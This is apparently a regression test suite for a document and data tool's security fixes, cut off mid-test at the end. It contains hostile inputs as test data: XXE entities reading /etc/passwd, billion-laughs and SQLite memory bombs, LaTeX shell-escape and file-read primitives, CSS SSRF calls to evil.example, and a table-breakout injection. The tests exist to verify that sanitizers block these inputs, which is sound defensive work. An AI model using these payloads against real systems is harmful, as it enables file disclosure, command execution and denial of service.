"""
Red-Team Round 5 — Python Security, Anti-ReDoS, Anti-OOM & Hardening Regression Suite
=====================================================================================
Covers all 9 confirmed Python Red-Team Round 5 breaks permanently fixed:
  C2  xlsx_export.py: unconditional _assert_no_xml_xxe on EVERY byte blob passed to ET.fromstring
      regardless of member extension (blocks Target="worksheets/sheet1.bin" XXE/Billion-Laughs)
  C3  sql_studio.py: bounded hex/quote/json_group_array/json_group_object/json_quote overrides,
      1_000-step progress handler, and recursive CTE string-doubling (s||s) rejection on Python 3.9
  C5  exporter.py, docx_export.py, mermaid_renderer.py, epub_fountain.py, stats.py:
      strictly O(N) linear scanners eliminating all 5 remaining quadratic ReDoS hangs
  C6  exporter.py & references/manager.py: LaTeX3/package-escape primitives (ExplSyntaxOn/Off,
      tex_*, luatex_*, sys_*, file_*, filecontentsdef, VerbatimOut, CatchFileEdef, inputminted,
      LoadClassWithOptions, pdfobj, \\usepackage{minted}) + strict mw-table cols & width validation
  H1  docx_export.py, odt_export.py, xlsx_export.py: ET.ParseError -> ValueError conversion
  H2  universal_import.py: multi-encoding XXE screening across ALL .xml/.rels/.xhtml/.opf/.ncx/
      .svg/.rdf members AND non-XML-extension .rels/.opf targets in XLSX, PPTX, and EPUB
  H3  vector_scale_presets.py, odt_export.py, svg_vector.py, svg_annotator.py:
      CSS image(), image-set(), cross-fade(), element() SSRF blocking in <style> & inline style
  H4  stat_engine.py: scale-normalized compute_vif preventing OverflowError on [1e200, -1e200]
  M1  table_exporter.py, calc_workbook.py, xlsx_export.py: fullwidth formula triggers
      (＝, ＋, －, ＠) neutralized in CSV/TSV + FIELDVALUE/ENCODEURL/CUBESETCOUNT blocked in formulas
"""

from __future__ import annotations

import io
import math
import os
import tempfile
import time
import unittest
import xml.etree.ElementTree as ET
import zipfile

from multi_writer.analysis.stats import strip_markup_for_readability
from multi_writer.core.universal_import import (
    UniversalImportError,
    _import_epub,
    _import_pptx,
    _import_xlsx,
    import_any_input,
)
from multi_writer.data_studio.calc_workbook import CalcWorkbook
from multi_writer.data_studio.dataset import TabularDataset
from multi_writer.data_studio.sql_studio import OfflineSqlEngine
from multi_writer.data_studio.stat_engine import compute_vif
from multi_writer.data_studio.svg_annotator import SvgAnnotationCanvas
from multi_writer.data_studio.table_exporter import TableExporter
from multi_writer.data_studio.vector_scale_presets import scale_svg_for_medium
from multi_writer.data_studio.xlsx_export import XlsxExporter, _is_dangerous_formula
from multi_writer.export.docx_export import (
    DocxEngine,
    _fenced_code_ranges,
    accept_all_changes,
    list_tracked_changes,
    reject_all_changes,
)
from multi_writer.export.epub_fountain import Epub3Exporter, FountainParser
from multi_writer.export.exporter import ManuscriptExporter
from multi_writer.export.mermaid_renderer import MermaidRenderer
from multi_writer.export.odt_export import OdtExporter, _sanitize_odt_svg_bytes
from multi_writer.references.manager import ReferenceItem
from multiwriter.docx_engine.svg_vector import _sanitize_svg_xml_bytes


def _write_zip(path: str, members: dict) -> str:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return path


class TestRT5C2XlsxNonXmlTargetXxe(unittest.TestCase):
    """C2: Unconditional _assert_no_xml_xxe before ET.fromstring regardless of member extension."""

    def _make_xlsx_with_sheet_target(self, path: str, target_rel: str, sheet_bytes: bytes) -> str:
        wb_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<sheets><sheet name="Data" sheetId="1" r:id="rId1"/></sheets></workbook>'
        ).encode("utf-8")
        rels_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            f'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" '
            f'Target="{target_rel}"/>'
            "</Relationships>"
        ).encode("utf-8")
        full_member = target_rel if target_rel.startswith("xl/") else f"xl/{target_rel.lstrip('/')}"
        return _write_zip(
            path,
            {
                "xl/workbook.xml": wb_xml,
                "xl/_rels/workbook.xml.rels": rels_xml,
                full_member: sheet_bytes,
            },
        )

    def test_c2_non_xml_extension_worksheet_xxe_blocked_utf8_and_utf16le(self) -> None:
        xxe_str = (
            '<?xml version="1.0"?>'
            '<!DOCTYPE ws [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            "<sheetData><row r=\"1\"><c r=\"A1\" t=\"inlineStr\"><is><t>&xxe;</t></is></c></row></sheetData>"
            "</worksheet>"
        )
        laughs_str = (
            '<?xml version="1.0"?>'
            '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]>'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>'
        )
        with tempfile.TemporaryDirectory() as td:
            for label, target, payload in (
                ("utf8_bin", "worksheets/sheet1.bin", xxe_str.encode("utf-8")),
                ("utf16le_bin", "worksheets/sheet1.bin", xxe_str.encode("utf-16-le")),
                ("utf16be_bin", "worksheets/sheet1.bin", b"\xfe\xff" + xxe_str.encode("utf-16-be")),
                ("billion_laughs_dat", "worksheets/sheet1.dat", laughs_str.encode("utf-8")),
            ):
                with self.subTest(case=label):
                    p = self._make_xlsx_with_sheet_target(os.path.join(td, f"{label}.xlsx"), target, payload)
                    with self.assertRaises(ValueError):
                        XlsxExporter.import_xlsx_raw(p)
                    with self.assertRaises(ValueError):
                        XlsxExporter.import_xlsx_sheets(p)

    def test_c2_valid_xlsx_roundtrip_unaffected(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = os.path.join(td, "ok.xlsx")
            XlsxExporter.export_sheets_to_xlsx(
                {"Metrics": {"columns": ["Tool", "F1"], "rows": [["CatBoost", 0.97]]}},
                p,
            )
            raw = XlsxExporter.import_xlsx_raw(p)
            self.assertIn("Metrics", raw)
            self.assertEqual(raw["Metrics"]["cells"][(1, 0)], "CatBoost")


class TestRT5C3SqlStudioMemoryAndRecursiveGuards(unittest.TestCase):
    """C3: Python 3.9 SQLite RAM-bomb overrides (hex/quote/json_group_*) + recursive s||s block."""

    def test_c3_dos_amplification_queries_blocked_fast(self) -> None:
        with OfflineSqlEngine(read_only=True, timeout_sec=1.0) as eng:
            dos_queries = [
                (
                    "recursive_s_concat_s",
                    "WITH RECURSIVE r(n, s) AS ("
                    "SELECT 1, 'aaaaaaaaaa' UNION ALL SELECT n+1, s||s FROM r WHERE n < 18"
                    ") SELECT length(s) FROM r",
                ),
                (
                    "recursive_qualified_self_concat",
                    "WITH RECURSIVE r(n, s) AS ("
                    "SELECT 1, 'abc' UNION ALL SELECT n+1, t.s || t.s FROM r AS t WHERE n < 18"
                    ") SELECT length(s) FROM r",
                ),
                (
                    "recursive_quoted_ident_concat",
                    'WITH RECURSIVE r(n, "s") AS ('
                    'SELECT 1, \'abc\' UNION ALL SELECT n+1, "s" || "s" FROM r WHERE n < 18'
                    ') SELECT length("s") FROM r',
                ),
                (
                    "recursive_mutual_concat",
                    "WITH RECURSIVE r(n, a, b) AS ("
                    "SELECT 1, 'x', 'y' UNION ALL SELECT n+1, a||b, b||a FROM r WHERE n < 20"
                    ") SELECT length(a) FROM r",
                ),
                (
                    "hex_x6_chain",
                    "SELECT length(hex(hex(hex(hex(hex(hex(zeroblob(1000000))))))))",
                ),
                (
                    "quote_x6_chain",
                    "SELECT length(quote(quote(quote(quote(quote(quote("
                    "replace(hex(zeroblob(500000)), '0', ''''))))))))",
                ),
                (
                    "json_group_array_cap",
                    "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 200) "
                    "SELECT length(json_group_array(printf('%100000s', 'a'))) FROM r",
                ),
                (
                    "json_group_object_cap",
                    "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 200) "
                    "SELECT length(json_group_object(n, printf('%100000s', 'a'))) FROM r",
                ),
            ]
            for label, sql in dos_queries:
                with self.subTest(case=label):
                    t0 = time.perf_counter()
                    res = eng.execute_query(sql, timeout_sec=1.0)
                    elapsed = time.perf_counter() - t0
                    self.assertFalse(res["ok"], f"{label} unexpectedly succeeded")
                    self.assertTrue(res["error"])
                    self.assertLess(elapsed, 0.5, f"{label} took {elapsed:.3f}s")

    def test_c3_timeout_never_blown_on_infinite_recursive_cte(self) -> None:
        with OfflineSqlEngine(read_only=True, timeout_sec=0.15) as eng:
            t0 = time.perf_counter()
            res = eng.execute_query(
                "WITH RECURSIVE cnt(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM cnt) SELECT count(*) FROM cnt",
                timeout_sec=0.15,
            )
            elapsed = time.perf_counter() - t0
            self.assertFalse(res["ok"])
            self.assertIn("timed out", (res["error"] or "").lower())
            self.assertLess(elapsed, 0.5, f"Timeout enforcement blew deadline: {elapsed:.3f}s")

    def test_c3_legitimate_hex_quote_json_and_tree_cte_work(self) -> None:
        ds_nodes = TabularDataset(
            name="nodes",
            columns=["id", "parent_id", "name"],
            rows=[[1, None, "root"], [2, 1, "child"], [3, 2, "leaf"]],
        )
        with OfflineSqlEngine(read_only=True, timeout_sec=2.0) as eng:
            eng.register_dataset("nodes", ds_nodes)

            r_hex = eng.execute_query("SELECT hex('abc'), hex(X'0a0b'), hex(NULL)")
            self.assertTrue(r_hex["ok"])
            self.assertEqual(r_hex["rows"], [["616263", "0A0B", ""]])

            r_q = eng.execute_query("SELECT quote('a''b'), quote(X'0a0b'), quote(NULL)")
            self.assertTrue(r_q["ok"])
            self.assertEqual(r_q["rows"], [["'a''b'", "X'0A0B'", "NULL"]])

            r_ja = eng.execute_query(
                "SELECT json_group_array(x) FROM (SELECT 1 AS x UNION ALL SELECT 'hi' UNION ALL SELECT NULL)"
            )
            self.assertTrue(r_ja["ok"])
            self.assertEqual(r_ja["rows"], [['[1,"hi",null]']])

            r_jo = eng.execute_query(
                "SELECT json_group_object(k, v) FROM (SELECT 'a' AS k, 1 AS v UNION ALL SELECT 'b', 'ok')"
            )
            self.assertTrue(r_jo["ok"])
            self.assertEqual(r_jo["rows"], [['{"a":1,"b":"ok"}']])

            # Legitimate hierarchical path concatenation (1 CTE ref + 1 joined table column) still allowed
            r_tree = eng.execute_query(
                "WITH RECURSIVE tree(id, path) AS ("
                "  SELECT id, name FROM nodes WHERE parent_id IS NULL "
                "  UNION ALL "
                "  SELECT n.id, t.path || '/' || n.name FROM nodes n JOIN tree t ON n.parent_id = t.id"
                ") SELECT path FROM tree ORDER BY id"
            )
            self.assertTrue(r_tree["ok"], r_tree["error"])
            self.assertEqual(r_tree["rows"], [["root"], ["root/child"], ["root/child/leaf"]])


class TestRT5C5QuadraticReDoSLinearScanners(unittest.TestCase):
    """C5: Strictly O(N) linear scanners across exporter, docx_export, mermaid_renderer, epub_fountain, stats."""

    def test_c5_import_latex_linear_on_unclosed_environments(self) -> None:
        cases = [
            ("table", r"\begin{table}" * 15_000),
            ("figure", r"\begin{figure}" * 15_000),
            ("abstract", r"\begin{abstract}" * 15_000),
            ("quote", r"\begin{quote}" * 15_000),
            ("enumerate", r"\begin{enumerate}" * 15_000),
            ("itemize_opt", r"\begin{itemize}[" * 15_000),
            ("lstlisting", r"\begin{lstlisting}" * 15_000),
            ("verbatim", r"\begin{verbatim}" * 15_000),
            ("tabular", r"\begin{tabular}" * 15_000),
            ("verb", r"\verb|x" * 15_000),
        ]
        for label, payload in cases:
            with self.subTest(case=label):
                t0 = time.perf_counter()
                out = ManuscriptExporter.import_latex(payload)
                elapsed = time.perf_counter() - t0
                self.assertIsInstance(out["content"], str)
                self.assertLess(elapsed, 0.1, f"import_latex({label}) took {elapsed:.3f}s")

        # Valid environments still round-trip accurately
        sample_tex = (
            r"\begin{document}"
            r"\begin{abstract}Summary here.\end{abstract}"
            r"\begin{quote}Quoted text.\end{quote}"
            r"\begin{enumerate}\item First\item Second\end{enumerate}"
            r"\begin{itemize}\item Bullet\end{itemize}"
            r"\begin{figure}\includegraphics{fig.png}\caption{Cap}\label{fig:a}\end{figure}"
            r"\begin{table}\begin{tabular}{lr}\toprule A & 1 \\ \bottomrule\end{tabular}\end{table}"
            r"\end{document}"
        )
        parsed = ManuscriptExporter.import_latex(sample_tex)["content"]
        self.assertIn("**Abstract:** Summary here.", parsed)
        self.assertIn("> Quoted text.", parsed)
        self.assertIn("1. First", parsed)
        self.assertIn("- Bullet", parsed)
        self.assertIn("![Cap](fig.png)", parsed)
        self.assertIn("| A | 1 |", parsed)

    def test_c5_docx_export_and_critic_linear(self) -> None:
        for label, payload in (
            ("critic_cmt", "{>>" * 15_000),
            ("critic_ins", "{++" * 15_000),
            ("critic_del", "{--" * 15_000),
            ("critic_sub", "{~~a~>" * 15_000),
            ("fenced_py", "```py\n" * 15_000),
        ):
            with self.subTest(helper=label):
                t0 = time.perf_counter()
                self.assertEqual(list_tracked_changes(payload), [])
                self.assertEqual(accept_all_changes(payload), payload)
                self.assertEqual(reject_all_changes(payload), payload)
                self.assertEqual(DocxEngine.apply_track_changes(payload, "accept_all"), payload)
                _fenced_code_ranges(payload)
                elapsed = time.perf_counter() - t0
                self.assertLess(elapsed, 0.1, f"Critic helpers({label}) took {elapsed:.3f}s")

        with tempfile.TemporaryDirectory() as td:
            for label, payload in (
                ("critic_cmt_docx", "{>>" * 15_000),
                ("critic_ins_docx", "{++" * 15_000),
                ("critic_del_docx", "{--" * 15_000),
                ("critic_sub_docx", "{~~a~>" * 15_000),
                ("fenced_py_docx", "```py\n" * 15_000),
            ):
                with self.subTest(export=label):
                    out_p = os.path.join(td, f"{label}.docx")
                    t0 = time.perf_counter()
                    DocxEngine.export_docx(payload, out_p)
                    elapsed = time.perf_counter() - t0
                    self.assertTrue(os.path.isfile(out_p))
                    self.assertLess(elapsed, 0.80, f"export_docx({label}) took {elapsed:.3f}s")

        # Valid CriticMarkup semantics preserved
        sample_cm = "Keep {++added++} {--gone--} {~~old~>new~~} {>>Note<<}."
        self.assertEqual(len(list_tracked_changes(sample_cm)), 3)
        self.assertEqual(DocxEngine.apply_track_changes(sample_cm, "accept_all"), "Keep added  new .")
        self.assertEqual(DocxEngine.apply_track_changes(sample_cm, "reject_all"), "Keep  gone old .")

    def test_c5_mermaid_renderer_init_directive_linear(self) -> None:
        t0 = time.perf_counter()
        svg = MermaidRenderer.render_svg("%%{" * 15_000)
        elapsed = time.perf_counter() - t0
        self.assertIn("<svg", svg)
        self.assertLess(elapsed, 0.05, f"MermaidRenderer.render_svg took {elapsed:.3f}s")

        valid_svg = MermaidRenderer.render_svg("%%{init: {'theme': 'base'}}%%\nflowchart TD\n  A[Start] --> B[End]")
        self.assertIn("Start", valid_svg)
        self.assertIn("End", valid_svg)

    def test_c5_fountain_parser_notes_and_boneyard_linear(self) -> None:
        for label, payload in (("notes", "[[" * 15_000), ("boneyard", "/*" * 15_000)):
            with self.subTest(case=label):
                t0 = time.perf_counter()
                doc = FountainParser.parse(payload)
                elapsed = time.perf_counter() - t0
                self.assertEqual(doc.notes, [])
                self.assertLess(elapsed, 0.05, f"FountainParser.parse({label}) took {elapsed:.3f}s")

        valid_doc = FountainParser.parse("INT. LAB - DAY\n\n/* hidden boneyard */\n[[Director note]]\nAction line.")
        self.assertEqual(valid_doc.notes, ["Director note"])
        self.assertFalse(any("hidden boneyard" in e.text for e in valid_doc.elements))

    def test_c5_stats_strip_markup_linear(self) -> None:
        for label, payload in (
            ("html_comment", "<!--" * 15_000),
            ("code_fence", "```" * 15_000),
            ("math_env", r"\begin{equation}" * 15_000),
            ("dollar_math", "$$" * 15_000),
            ("bracket_math", r"\[" * 15_000),
            ("html_tag", "<" * 15_000),
            ("md_link", "[a](" * 15_000),
        ):
            with self.subTest(case=label):
                t0 = time.perf_counter()
                out = strip_markup_for_readability(payload)
                elapsed = time.perf_counter() - t0
                self.assertIsInstance(out, str)
                self.assertLess(elapsed, 0.05, f"strip_markup_for_readability({label}) took {elapsed:.3f}s")

        clean = strip_markup_for_readability("Hello <!-- secret --> world ```py\nx=1\n``` and [Link](https://x.io).")
        self.assertNotIn("secret", clean)
        self.assertNotIn("x=1", clean)
        self.assertIn("Hello", clean)
        self.assertIn("Link", clean)


class TestRT5C6Latex3PrimitivesAndMwTableValidation(unittest.TestCase):
    """C6: Block LaTeX3/package-escape primitives + strict mw-table cols & width allowlists."""

    _NEW_PRIMITIVES = (
        r"\ExplSyntaxOn",
        r"\ExplSyntaxOff",
        r"\tex_input:D{/etc/passwd}",
        r"\luatex_directlua:D{os.execute('id')}",
        r"\sys_shell_now:n{id}",
        r"\sys_load_backend:n{evil}",
        r"\file_if_exist_input:n{/etc/passwd}",
        r"\filecontentsdef\mycode{evil}",
        r"\VerbatimOut{evil.sh}",
        r"\begin{VerbatimOut}{evil.sh}",
        r"\CatchFileEdef\myvar{/etc/passwd}{}",
        r"\inputminted{python}{/etc/passwd}",
        r"\LoadClassWithOptions{article}",
        r"\pdfobj{/Type /Evil}",
    )

    def test_c6_latex3_and_package_escape_primitives_neutralized(self) -> None:
        for payload in self._NEW_PRIMITIVES:
            with self.subTest(payload=payload):
                # Body LaTeX neutralization
                res_body = ManuscriptExporter._neutralize_dangerous_latex(payload)
                self.assertTrue(
                    res_body.startswith(r"\textbackslash{}"),
                    f"Body neutralization missed {payload!r}: {res_body!r}",
                )
                # Preamble LaTeX neutralization
                res_pre = ManuscriptExporter._neutralize_dangerous_latex(payload, allow_safe_usepackage=True)
                self.assertTrue(
                    res_pre.startswith(r"\textbackslash{}"),
                    f"Preamble neutralization missed {payload!r}: {res_pre!r}",
                )
                # BibTeX field neutralization
                ref = ReferenceItem(citekey="rt5_test", title=f"Study {payload} end")
                bib = ref.to_bibtex()
                self.assertIn(r"\textbackslash{}", bib, f"BibTeX missed {payload!r}: {bib!r}")

        # \usepackage{minted} blocked in preamble mode
        for up in (r"\usepackage{minted}", r"\usepackage[cache=false]{minted}"):
            res_up = ManuscriptExporter._neutralize_dangerous_latex(up, allow_safe_usepackage=True)
            self.assertIn(r"\textbackslash{}usepackage", res_up)

    def test_c6_mw_table_cols_and_width_strictly_validated(self) -> None:
        hostile_md = (
            '<!-- mw-table: {"env": "tabularx", "width": "\\\\textbf{PWN}", '
            '"cols": "l}\\\\textbf{BREAKOUT}\\\\textbf{"} -->\n'
            "| Metric | Value |\n"
            "| :--- | ---: |\n"
            "| F1 | 0.98 |\n"
        )
        tex = ManuscriptExporter.export_latex(hostile_md)
        self.assertNotIn("BREAKOUT", tex)
        self.assertNotIn(r"\textbf{PWN}", tex)
        self.assertIn(r"\begin{tabularx}{\textwidth}{lr}", tex)

        valid_md = (
            '<!-- mw-table: {"env": "tabularx", "width": "0.9\\\\linewidth", "cols": "|l|X|"} -->\n'
            "| Metric | Value |\n"
            "| --- | --- |\n"
            "| F1 | 0.98 |\n"
        )
        valid_tex = ManuscriptExporter.export_latex(valid_md)
        self.assertIn(r"\begin{tabularx}{0.9\linewidth}{|l|X|}", valid_tex)


class TestRT5H1MalformedXmlRaisesValueError(unittest.TestCase):
    """H1: Malformed XML in DOCX, ODT, and XLSX raises ValueError, NEVER raw ET.ParseError."""

    def test_h1_docx_corrupt_xml_raises_value_error(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = _write_zip(
                os.path.join(td, "bad.docx"),
                {"word/document.xml": b"<w:document><w:body><unclosed>"},
            )
            with self.assertRaises(ValueError) as ctx1:
                DocxEngine.import_docx(p)
            self.assertNotIsInstance(ctx1.exception, ET.ParseError)

            with self.assertRaises(ValueError) as ctx2:
                DocxEngine.extract_docx_comments_and_revisions(p)
            self.assertNotIsInstance(ctx2.exception, ET.ParseError)

    def test_h1_odt_corrupt_xml_raises_value_error(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = _write_zip(
                os.path.join(td, "bad.odt"),
                {
                    "mimetype": b"application/vnd.oasis.opendocument.text",
                    "content.xml": b"<office:document-content><unclosed>",
                },
            )
            with self.assertRaises(ValueError) as ctx:
                OdtExporter.import_odt(p)
            self.assertNotIsInstance(ctx.exception, ET.ParseError)

    def test_h1_xlsx_corrupt_xml_members_raise_value_error(self) -> None:
        valid_wb = (
            b'<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            b'<sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>'
        )
        valid_rels = (
            b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" '
            b'Target="worksheets/sheet1.xml"/></Relationships>'
        )
        valid_ws = b'<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>'
        broken = b"<root><broken"

        with tempfile.TemporaryDirectory() as td:
            variants = {
                "sharedStrings": {
                    "xl/sharedStrings.xml": broken,
                    "xl/workbook.xml": valid_wb,
                    "xl/_rels/workbook.xml.rels": valid_rels,
                    "xl/worksheets/sheet1.xml": valid_ws,
                },
                "rels": {
                    "xl/workbook.xml": valid_wb,
                    "xl/_rels/workbook.xml.rels": broken,
                    "xl/worksheets/sheet1.xml": valid_ws,
                },
                "workbook": {
                    "xl/workbook.xml": broken,
                    "xl/_rels/workbook.xml.rels": valid_rels,
                    "xl/worksheets/sheet1.xml": valid_ws,
                },
                "worksheet": {
                    "xl/workbook.xml": valid_wb,
                    "xl/_rels/workbook.xml.rels": valid_rels,
                    "xl/worksheets/sheet1.xml": broken,
                },
            }
            for label, members in variants.items():
                with self.subTest(member=label):
                    p = _write_zip(os.path.join(td, f"bad_{label}.xlsx"), members)
                    with self.assertRaises(ValueError) as ctx:
                        XlsxExporter.import_xlsx_raw(p)
                    self.assertNotIsInstance(ctx.exception, ET.ParseError)


class TestRT5H2UniversalImportAllMemberXxe(unittest.TestCase):
    """H2: Multi-encoding XXE screening across ALL XML/rels/xhtml/opf/ncx/svg/rdf + non-XML targets."""

    def test_h2_xlsx_utf16le_styles_and_non_xml_target_blocked(self) -> None:
        xxe_u16 = '<?xml version="1.0"?><!DOCTYPE s [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><styleSheet/>'.encode("utf-16-le")
        valid_ws = b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>'
        with tempfile.TemporaryDirectory() as td:
            p1 = _write_zip(
                os.path.join(td, "styles_xxe.xlsx"),
                {"xl/styles.xml": xxe_u16, "xl/worksheets/sheet1.xml": valid_ws},
            )
            with self.assertRaises(UniversalImportError):
                _import_xlsx(p1)

            rels_bin = (
                b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" '
                b'Target="styles.bin"/></Relationships>'
            )
            p2 = _write_zip(
                os.path.join(td, "bin_xxe.xlsx"),
                {
                    "xl/_rels/workbook.xml.rels": rels_bin,
                    "xl/styles.bin": xxe_u16,
                    "xl/worksheets/sheet1.xml": valid_ws,
                },
            )
            with self.assertRaises(UniversalImportError):
                _import_xlsx(p2)

    def test_h2_pptx_utf16le_presentation_and_non_xml_target_blocked(self) -> None:
        xxe_u16 = '<?xml version="1.0"?><!DOCTYPE p [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><presentation/>'.encode("utf-16-le")
        valid_slide = (
            b'<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
            b'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">'
            b"<p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Hello</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>"
        )
        with tempfile.TemporaryDirectory() as td:
            p1 = _write_zip(
                os.path.join(td, "pres_xxe.pptx"),
                {"ppt/presentation.xml": xxe_u16, "ppt/slides/slide1.xml": valid_slide},
            )
            with self.assertRaises(UniversalImportError):
                _import_pptx(p1, "pptx")

            rels_bin = (
                b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" '
                b'Target="../notesSlides/notes1.bin"/></Relationships>'
            )
            p2 = _write_zip(
                os.path.join(td, "notes_bin_xxe.pptx"),
                {
                    "ppt/slides/slide1.xml": valid_slide,
                    "ppt/slides/_rels/slide1.xml.rels": rels_bin,
                    "ppt/notesSlides/notes1.bin": xxe_u16,
                },
            )
            with self.assertRaises(UniversalImportError):
                _import_pptx(p2, "pptx")

    def test_h2_epub_utf16le_ncx_xhtml_and_non_xml_opf_target_blocked(self) -> None:
        container = (
            b'<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">'
            b'<rootfiles><rootfile full-path="OEBPS/content.opf"/></rootfiles></container>'
        )
        opf = (
            b'<package xmlns="http://www.idpf.org/2007/opf">'
            b'<metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Book</dc:title></metadata>'
            b'<manifest><item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/>'
            b'<item id="extra" href="extra.dat" media-type="application/octet-stream"/></manifest>'
            b'<spine><itemref idref="c1"/></spine></package>'
        )
        ok_xhtml = b"<!DOCTYPE html><html><body><p>Clean chapter.</p></body></html>"
        xxe_u16 = '<?xml version="1.0"?><!DOCTYPE ncx [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><ncx/>'.encode("utf-16-le")
        xxe_xhtml = '<!DOCTYPE html [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><html><body>&xxe;</body></html>'.encode("utf-16-le")

        with tempfile.TemporaryDirectory() as td:
            p1 = _write_zip(
                os.path.join(td, "ncx_xxe.epub"),
                {
                    "META-INF/container.xml": container,
                    "OEBPS/content.opf": opf,
                    "OEBPS/ch1.xhtml": ok_xhtml,
                    "OEBPS/toc.ncx": xxe_u16,
                },
            )
            with self.assertRaises(UniversalImportError):
                _import_epub(p1)

            p2 = _write_zip(
                os.path.join(td, "xhtml_xxe.epub"),
                {
                    "META-INF/container.xml": container,
                    "OEBPS/content.opf": opf,
                    "OEBPS/ch1.xhtml": xxe_xhtml,
                },
            )
            with self.assertRaises(UniversalImportError):
                _import_epub(p2)

            p3 = _write_zip(
                os.path.join(td, "opf_dat_xxe.epub"),
                {
                    "META-INF/container.xml": container,
                    "OEBPS/content.opf": opf,
                    "OEBPS/ch1.xhtml": ok_xhtml,
                    "OEBPS/extra.dat": xxe_u16,
                },
            )
            with self.assertRaises(UniversalImportError):
                _import_epub(p3)

            # Genuine Multi-Writer EPUB 3 export (with bare <!DOCTYPE html>) still imports cleanly!
            legit_epub = os.path.join(td, "legit.epub")
            Epub3Exporter.export_epub(
                [{"title": "Chapter 1", "content": "Hello clean EPUB world."}],
                legit_epub,
                title="Clean Book",
                author="Tester",
            )
            imp = import_any_input(legit_epub)
            self.assertEqual(imp.detected_format, "epub")
            self.assertIn("Hello clean EPUB world.", imp.markdown)


class TestRT5H3CssImageCrossFadeElementSsrf(unittest.TestCase):
    """H3: Block CSS image(), image-set(), cross-fade(), element() across all 4 Python SVG sanitizers."""

    def test_h3_all_four_python_svg_sanitizers_block_css_ssrf_functions(self) -> None:
        svg_payload = (
            '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="80" viewBox="0 0 120 80">'
            "<style>"
            '.a { background: image("https://evil.example/s1.png"); fill: #1d4ed8; }'
            '.b { background: -webkit-cross-fade(50% "https://evil.example/s2.png", white); }'
            '.c { background: cross-fade(50% "https://evil.example/s3.png", black); }'
            ".d { background: -moz-element(#leak); }"
            '.e { background: \\69 mage("https://evil.example/s4.png"); }'
            "</style>"
            '<rect width="20" height="20" style=\'background: image("https://evil.example/i1.png"); fill: #1d4ed8;\'/>'
            '<rect width="20" height="20" style=\'background: cross-fade(50% "https://evil.example/i2.png", red);\'/>'
            '<rect width="20" height="20" style=\'background: -webkit-image-set("https://evil.example/i3.png" 1x);\'/>'
            '<rect width="20" height="20" style="background: element(#leak2); fill: #0f172a;"/>'
            "</svg>"
        )

        # 1. vector_scale_presets
        out_vsp = scale_svg_for_medium(svg_payload, "a4_thesis")
        # 2. odt_export
        out_odt = (_sanitize_odt_svg_bytes(svg_payload.encode("utf-8")) or b"").decode("utf-8")
        # 3. svg_vector
        out_vec = (_sanitize_svg_xml_bytes(svg_payload.encode("utf-8")) or b"").decode("utf-8")
        # 4. svg_annotator
        canvas = SvgAnnotationCanvas("170mm")
        canvas.load_base_svg(svg_payload)
        out_ann = canvas.export_svg()

        for name, out_svg in (
            ("vector_scale_presets", out_vsp),
            ("odt_export", out_odt),
            ("svg_vector", out_vec),
            ("svg_annotator", out_ann),
        ):
            with self.subTest(sanitizer=name):
                low = out_svg.lower()
                self.assertNotIn("evil.example", low)
                self.assertNotIn("cross-fade(", low)
                self.assertNotIn("image-set(", low)
                self.assertNotIn("image(", low)
                self.assertNotIn("element(", low)
                self.assertIn("#1d4ed8", low)


class TestRT5H4ComputeVifOverflowFree(unittest.TestCase):
    """H4: Scale-normalized compute_vif never raises OverflowError on [1e200, -1e200]."""

    def test_h4_extreme_magnitudes_overflow_free_and_scale_invariant(self) -> None:
        base_x = [
            [1.0, 2.0, 0.5],
            [-1.0, 1.0, 1.5],
            [0.5, -2.0, -0.5],
            [-0.5, 0.5, 2.0],
            [0.25, -1.5, 0.75],
            [-0.75, 1.25, -1.25],
